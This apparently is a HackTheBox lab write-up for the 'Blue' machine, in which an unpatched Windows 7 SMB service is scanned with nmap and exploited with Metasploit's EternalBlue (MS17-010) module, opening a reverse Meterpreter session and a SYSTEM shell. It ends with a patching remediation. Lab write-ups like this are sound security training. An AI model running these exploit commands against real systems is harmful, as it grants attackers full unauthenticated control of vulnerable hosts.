# Blue — HackTheBox Writeup

**Platform:** HackTheBox | **Difficulty:** Easy | **Target IP:** 10.129.152.70 | **Attacker IP:** 10.10.15.130

## Machine info

![Blue machine card](images/01-machine-card.png)

## Summary

**Blue** is a HackTheBox machine built around an unpatched Windows 7 host whose SMB service is vulnerable to the EternalBlue MS17-010 remote code execution flaw, exploited directly through Metasploit to obtain a SYSTEM-level Meterpreter session.

**Attack chain:** MS17-010 Remote Code Execution → Meterpreter Session → SYSTEM

## 1. Reconnaissance

Reconnaissance began with a TCP port scan including vulnerability scripts.

```
nmap -sS -sV --script=vuln -oN scan.txt 10.129.152.70

PORT      STATE SERVICE      VERSION
135/tcp   open  msrpc        Microsoft Windows RPC
139/tcp   open  netbios-ssn  Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds Microsoft Windows 7 - 10 microsoft-ds (workgroup: WORKGROUP)
49152/tcp open  msrpc        Microsoft Windows RPC
49153/tcp open  msrpc        Microsoft Windows RPC
49154/tcp open  msrpc        Microsoft Windows RPC
49155/tcp open  msrpc        Microsoft Windows RPC
49156/tcp open  msrpc        Microsoft Windows RPC
49157/tcp open  msrpc        Microsoft Windows RPC
Service Info: Host: HARIS-PC; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb-vuln-ms17-010: 
|   VULNERABLE:
|   Remote Code Execution vulnerability in Microsoft SMBv1 servers (ms17-010)
|     State: VULNERABLE
|     IDs:  CVE:CVE-2017-0143
|     Risk factor: HIGH
|       A critical remote code execution vulnerability exists in Microsoft SMBv1
|        servers (ms17-010).
|           
|     Disclosure date: 2017-03-14
|     References:
|       https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2017-0143
|       https://technet.microsoft.com/en-us/library/security/ms17-010.aspx
|_      https://blogs.technet.microsoft.com/msrc/2017/05/12/customer-guidance-for-wannacrypt-attacks/
|_smb-vuln-ms10-054: false
|_smb-vuln-ms10-061: NT_STATUS_OBJECT_NAME_NOT_FOUND
```

The scan found a Windows host running an SMB service that `smb-vuln-ms17-010` flagged as vulnerable to the EternalBlue remote code execution flaw, CVE-2017-0143.

## 2. Remote Code Execution via MS17-010

The `ms17_010_eternalblue` module was selected and configured against the target:

```
msf > use exploit/windows/smb/ms17_010_eternalblue
msf exploit(windows/smb/ms17_010_eternalblue) > set rhosts 10.129.152.70
msf exploit(windows/smb/ms17_010_eternalblue) > set lhost 10.10.15.130
```

The exploit was launched, triggering the vulnerability and opening a Meterpreter session:

![Meterpreter session opened via MS17-010](images/02-meterpreter-session.png)

SYSTEM privileges were confirmed directly:

```
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
```

A native shell was then obtained:

```
meterpreter > shell
Process 2496 created.
Channel 1 created.
Microsoft Windows [Version 6.1.7601]
Copyright (c) 2009 Microsoft Corporation.  All rights reserved.

C:\Windows\system32>
```

Both target files were present directly on the desktops of `haris` and `Administrator`.

![User target file](images/03-user-flag.png)

![Root target file](images/04-root-flag.png)

## Root Cause & Remediation

| Issue | Fix |
|---|---|
| Unpatched Windows 7 SMB service vulnerable to the MS17-010 EternalBlue remote code execution flaw, allowing unauthenticated SYSTEM-level access | Apply the MS17-010 security update and keep the OS on a current, supported patch level |
